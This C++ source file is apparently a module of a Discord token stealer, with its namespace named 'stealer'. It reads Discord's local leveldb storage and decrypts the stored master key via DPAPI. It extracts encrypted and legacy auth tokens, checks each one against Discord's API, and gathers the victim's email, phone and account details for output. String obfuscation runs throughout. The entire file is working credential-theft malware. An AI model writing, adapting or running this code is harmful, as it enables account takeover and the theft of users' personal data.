#include "discord_token.hpp"
#include "../util/crypto.hpp"
#include "../util/xstr.hpp"
#include <windows.h>
#include <shlobj.h>
#include <filesystem>
#include <fstream>
#include <regex>
#include <set>
#include <curl/curl.h>
#include <nlohmann/json.hpp>
#include <sstream>

using json = nlohmann::json;
namespace fs = std::filesystem;

namespace stealer {

static const std::vector<std::pair<std::string,std::string>> DC_PATHS = {
    {"Discord",        "discord\\Local Storage\\leveldb"},
    {"Discord Canary", "discordcanary\\Local Storage\\leveldb"},
    {"Discord PTB",    "discordptb\\Local Storage\\leveldb"},
};

static std::string get_roaming() {
    char b[MAX_PATH];
    SHGetFolderPathA(nullptr, CSIDL_APPDATA, nullptr, 0, b);
    return b;
}

static std::vector<uint8_t> b64_decode(const std::string& in) {
    static const std::string chars =
        "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    std::vector<uint8_t> out;
    int val=0, valb=-8;
    for (unsigned char c : in) {
        if (c=='=') break;
        int pos=chars.find(c);
        if (pos==(int)std::string::npos) continue;
        val=(val<<6)+pos; valb+=6;
        if (valb>=0){out.push_back((val>>valb)&0xFF);valb-=8;}
    }
    return out;
}

static std::vector<uint8_t> get_dc_key(const std::string& rel) {
    fs::path ls = fs::path(get_roaming()) / rel / ".." / "Local State";
    ls = ls.lexically_normal();
    if (!fs::exists(ls)) return {};
    std::ifstream f(ls);
    std::string c((std::istreambuf_iterator<char>(f)), {});
    auto j = json::parse(c, nullptr, false);
    if (j.is_discarded()) return {};
    auto raw = b64_decode(j["os_crypt"]["encrypted_key"].get<std::string>());
    if (raw.size() < 5) return {};
    std::vector<uint8_t> enc(raw.begin()+5, raw.end());
    return cr::decrypt_dpapi(enc);
}

static size_t wcb(char* p, size_t s, size_t n, std::string* str) {
    str->append(p,s*n); return s*n;
}

static json validate(const std::string& token) {
    CURL* curl = curl_easy_init();
    if (!curl) return {};
    std::string resp;
    struct curl_slist* h = nullptr;
    h = curl_slist_append(h, (XS("Authorization: ")+token).c_str());
    h = curl_slist_append(h, XS("Content-Type: application/json").c_str());
    h = curl_slist_append(h, XS("User-Agent: Mozilla/5.0").c_str());
    curl_easy_setopt(curl, CURLOPT_URL, XS("https://discord.com/api/v9/users/@me").c_str());
    curl_easy_setopt(curl, CURLOPT_HTTPHEADER, h);
    curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, wcb);
    curl_easy_setopt(curl, CURLOPT_WRITEDATA, &resp);
    curl_easy_setopt(curl, CURLOPT_SSL_VERIFYPEER, 1L);
    curl_easy_setopt(curl, CURLOPT_TIMEOUT, 10L);
    curl_easy_perform(curl);
    curl_slist_free_all(h);
    curl_easy_cleanup(curl);
    return json::parse(resp, nullptr, false);
}

std::vector<DiscordToken> steal_discord_tokens() {
    std::vector<DiscordToken> res;
    std::string roaming = get_roaming();
    static const std::regex enc_re(R"(dQw4w9WgXcQ:[^\"]*)", std::regex::optimize);
    static const std::regex leg_re(R"(([\w-]{24}\.[\w-]{6}\.[\w-]{27}|mfa\.[\w-]{84}))",
                                    std::regex::optimize);
    for (auto& [name, rel] : DC_PATHS) {
        fs::path dir = fs::path(roaming) / rel;
        if (!fs::exists(dir)) continue;
        auto key = get_dc_key(rel);
        std::set<std::string> seen;
        for (auto& entry : fs::directory_iterator(dir)) {
            auto ext = entry.path().extension().string();
            if (ext != ".ldb" && ext != ".log") continue;
            std::ifstream f(entry.path(), std::ios::binary);
            std::string content((std::istreambuf_iterator<char>(f)), {});
            // Chiffrés
            if (!key.empty()) {
                std::sregex_iterator it(content.begin(), content.end(), enc_re), end;
                for (; it != end; ++it) {
                    std::string b64 = it->str().substr(it->str().find(':')+1);
                    auto raw = b64_decode(b64);
                    std::string token = cr::decrypt_chromium_value(key, raw);
                    if (token.empty() || seen.count(token)) continue;
                    seen.insert(token);
                    auto info = validate(token);
                    if (info.is_discarded() || !info.contains("id")) continue;
                    DiscordToken dt;
                    dt.client_name = name; dt.token = token;
                    dt.user_id = info.value("id","");
                    dt.username = info.value("username","")+"#"+info.value("discriminator","");
                    dt.email = info.value("email",""); dt.phone = info.value("phone","");
                    dt.has_nitro = info.contains("premium_type");
                    dt.nitro_type = info.value("premium_type",0);
                    res.push_back(std::move(dt));
                }
            }
            // Legacy
            std::sregex_iterator it2(content.begin(), content.end(), leg_re), end2;
            for (; it2 != end2; ++it2) {
                std::string token = it2->str();
                if (seen.count(token)) continue;
                seen.insert(token);
                auto info = validate(token);
                if (info.is_discarded() || !info.contains("id")) continue;
                DiscordToken dt;
                dt.client_name = name; dt.token = token;
                dt.user_id = info.value("id","");
                dt.username = info.value("username","")+"#"+info.value("discriminator","");
                dt.email = info.value("email",""); dt.phone = info.value("phone","");
                dt.has_nitro = info.contains("premium_type");
                dt.nitro_type = info.value("premium_type",0);
                res.push_back(std::move(dt));
            }
        }
    }
    return res;
}

std::string format_discord_tokens(const std::vector<DiscordToken>& tokens) {
    std::ostringstream ss;
    ss << "=== Discord Tokens (" << tokens.size() << ") ===\n";
    for (auto& t : tokens)
        ss << "Client: " << t.client_name << "\nToken: " << t.token
           << "\nUser: " << t.username << " (ID: " << t.user_id << ")"
           << "\nEmail: " << t.email << "\nPhone: " << t.phone
           << "\nNitro: " << (t.has_nitro ? "Yes" : "No") << "\n\n";
    return ss.str();
}

} // namespace stealer